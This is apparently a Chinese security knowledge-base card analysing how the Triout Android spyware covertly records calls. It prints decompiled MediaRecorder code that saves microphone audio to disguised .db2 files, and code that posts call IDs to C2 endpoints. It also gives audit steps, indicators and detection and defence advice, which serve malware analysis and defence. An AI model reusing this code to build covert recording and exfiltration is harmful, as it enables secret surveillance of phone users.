---
id: mobile-android-spyware-mediarecorder-call-recording-prefix-db2-post-callid
title: Android 间谍软件通话录音：MediaRecorder（setAudioSource(1) MIC、setOutputFormat(1)、setAudioEncoder(1)）录制到 files/prefix/<id>-<h>-<时间>.db2，通话事件另以 pid+callid POST /outcall3.php 与 /incall3.php
type: scenario
domain: mobile
path: mobile/android
technique: spyware-mediarecorder-call-recording-db2-callid-post
tags:
- mobile
- android
- spyware
- mediarecorder
- call-recording
- audio
- exfiltration
- triout
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1440
  verified_at: '2026-12-20T21:25:53+08:00'
  notes: 已对照原文与图 09、12 核对：setAudioSource(1)/setOutputFormat(1)/setAudioEncoder(1)、files/prefix/<id>-<h>-时间.db2、pid+callid POST /outcall3.php 与 /incall3.php、tcpdump pid=0&callid=123456789 返回 ok 均一致；原文未给电话状态监听触发点与录音上传调用点，卡内已如实注明。无真实 C2 IP/域名/邮箱与来源方/作者名。
url: /docs/mobile/android/mobile-android-spyware-mediarecorder-call-recording-prefix-db2-post-callid/
draft: false
kb_aliases:
- Android 通话录音 MediaRecorder
- setAudioSource(1) 通话录音
- files/prefix .db2 录音
- /outcall3.php
- /incall3.php
- pid callid 上报
- Triout 通话录音
---

## 一句话结论

Triout 间谍软件在通话时用 `MediaRecorder`（`setAudioSource(1)` MIC 音源、`setOutputFormat(1)`、`setAudioEncoder(1)`）把通话内容录到应用私有目录 `context.getFilesDir().getParent() + "/prefix/"` 下的 `.db2` 文件（文件名由 `v.c().a()` 设备 ID + 时间组件拼接，原文称随机生成），随后上传 C2；同时把拨出/接入呼叫事件以 `pid` + `callid` 表单 POST 到 `/outcall3.php`、`/incall3.php`。

## 原理

- **录音实现**（反编译片段，原文截图）：

  ```java
  String stringBuilder = new StringBuilder(String.valueOf(obj)).append(v.c().a())
      .append("-").append(h).append("-").append("05-02-08-36-18").toString();
  k = stringBuilder;
  try {
      j = new StringBuilder(String.valueOf(context.getFilesDir().getParent()))
          .append("/prefix/").append(stringBuilder).append(".db2").toString();
  } catch (Exception e2) { e2.printStackTrace(); }
  a = new MediaRecorder();
  a.setAudioSource(1);    // MediaRecorder.AudioSource.MIC
  a.setOutputFormat(1);   // MediaRecorder.OutputFormat.THREE_GPP
  a.setAudioEncoder(1);   // MediaRecorder.AudioEncoder.AMR_NB
  a.setOutputFile(j);
  try { a.prepare(); } catch (IllegalStateException e3) { ... } catch (IOException e4) { ... }
  a.start();
  e = true;
  ```

  输出文件落在 `context.getFilesDir().getParent() + "/prefix/"`（即 `/data/data/<包名>/prefix/`）下，扩展名 `.db2`（伪装成数据库文件）；文件名由 `v.c().a()`（默认 `"0"` 的设备 ID）、变量 `h` 与时间串拼接。
- **呼叫事件上报**（同一框架，两个同名重载方法）：

  ```java
  // 拨出
  HttpPost httpPost = new HttpPost("http://" + this.b + "/outcall3.php");
  arrayList.add(new BasicNameValuePair("pid", str));
  arrayList.add(new BasicNameValuePair("callid", str2));
  // 接入
  HttpPost httpPost2 = new HttpPost("http://" + this.l + "/incall3.php");
  // 同样为 pid + callid
  ```

  走旧版 Apache HttpClient，`UrlEncodedFormEntity` 表单提交；抓包显示 `pid=0&callid=123456789`，C2 返回 `ok`。
- **录音外传**：原文称录制的文件随后被发送到 C2 服务器；同框架的文件上传由 `HttpURLConnection` 手工 multipart 实现（`boundary=******`、文件域 `uploaded_file`、1MB 分块，`/upcal.php` 在 HTTP 200 后删除本地文件），详见关联的 Triout 家族卡。
- **成立原因**：应用被授予 `RECORD_AUDIO` 后，`MediaRecorder` 以 MIC 音源在应用进程内录音不受界面约束；私有目录下的 `.db2` 文件名不易被用户察觉；录音与呼叫元数据（pid/callid）分开走两个端点，便于 C2 侧关联。

## 触发条件

- Android 应用申请并获授 `RECORD_AUDIO` 权限（原文未列出完整权限清单）。
- 样本在通话（拨出/接入）时触发录音函数（原文只给出录音函数体与呼叫事件上报代码，未展示电话状态监听代码；原文称"对拨出和接入的电话，pid 和 callid 都会发送给 C2"）。
- C2 可达（明文 HTTP 80，硬编码 IP）。
- 早期 Android 版本对后台录音/通话录音限制较松；较新系统限制了后台使用麦克风，需结合实际版本评估。

## 利用步骤

1. 静态审计：在 jadx 中搜索 `MediaRecorder`、`setAudioSource(1)`、`.db2`、`/prefix/`，定位录音函数与输出路径拼接；确认 `setOutputFormat(1)`（THREE_GPP）与 `setAudioEncoder(1)`（AMR_NB）。
2. 搜索 `/outcall3.php`、`/incall3.php` 与 `BasicNameValuePair("pid"…)`、`BasicNameValuePair("callid"…)`，确认呼叫事件的表单字段。
3. 在授权测试设备上安装样本并授予录音/电话权限，拨出或接入一次电话；`adb shell` 查看 `/data/data/<包名>/prefix/*.db2` 是否生成录音文件。
4. 抓包确认 `/outcall3.php`、`/incall3.php` 的 `pid=...&callid=...` 请求与 `ok` 响应，以及后续文件 multipart 上传。
5. 归档 IoC：端点名、字段名（`pid`、`callid`）、文件名模式（`.db2`）、UA `Apache-HttpClient/UNAVAILABLE (java 1.4)`。

## PoC

```text
# 抓包样例（原文字段）
POST /outcall3.php HTTP/1.1
Content-Type: application/x-www-form-urlencoded
User-Agent: Apache-HttpClient/UNAVAILABLE (java 1.4)

pid=0&callid=123456789  => 200 ok

POST /incall3.php HTTP/1.1
...
pid=0&callid=123456789  => 200 ok
```

```java
// 录音片段（反编译，最小化）
MediaRecorder a = new MediaRecorder();
a.setAudioSource(1);   // MIC
a.setOutputFormat(1);  // THREE_GPP
a.setAudioEncoder(1);  // AMR_NB
a.setOutputFile(context.getFilesDir().getParent() + "/prefix/"
    + String.valueOf(v.c().a()) + "-" + h + "-" + "05-02-08-36-18" + ".db2");
a.prepare();
a.start();
```

原文未给出完整触发链（电话状态监听）与录音上传的调用点，以上为文中给出的关键片段。

## 变体与关联

- 关联：[[mobile-android-triout-spyware-repackaged-php-endpoint-c2-profile]]（同家族 C2 端点与 multipart 上传全貌）；[[mobile-android-spyware-camera-facing-enum-takepicture-onpicturetaken-multipart-pps-upload]]（同家族拍照外传）。
- 关联（其他家族录音实现）：[[mobile-android-anubis-banker-command-map]]（`setAudioSource(1)` + `setOutputFormat(3)` 通话/环境录音，`sound[]` 上传）；[[mobile-android-ahmyth-rat-static-command-map]]（MicManager 录到缓存目录后 Socket.IO 回传）；[[mobile-android-exported-service-record-audio-permission-redelegation]]（借用受害者应用录音权限的权限再委托）。
- 变体：输出路径/扩展名可换（`.db2`、`.amr`、`.3gp`）；上传可走 multipart 或 Base64 表单。

## 检测与防御

- **静态检测**：`MediaRecorder` 搭配 `setAudioSource(1)` 且输出路径为私有目录、扩展名伪装（`.db2`）；同时申请录音权限与电话状态/通话记录权限；字符串 `/outcall3.php`、`/incall3.php`、`pid`/`callid` 字段名。
- **动态检测**：无前台界面时 `MediaRecorder.start()` 与通话状态变化时间重合；`/data/data/<包名>/prefix/` 下出现 `.db2` 音频；异常 HTTP 表单上报。
- **防御/处置**：从严授予 `RECORD_AUDIO`；应用商店检测重打包 + 调试证书签名样本；封禁 C2；对疑似受害设备检查通话录音与通话记录外泄范围。
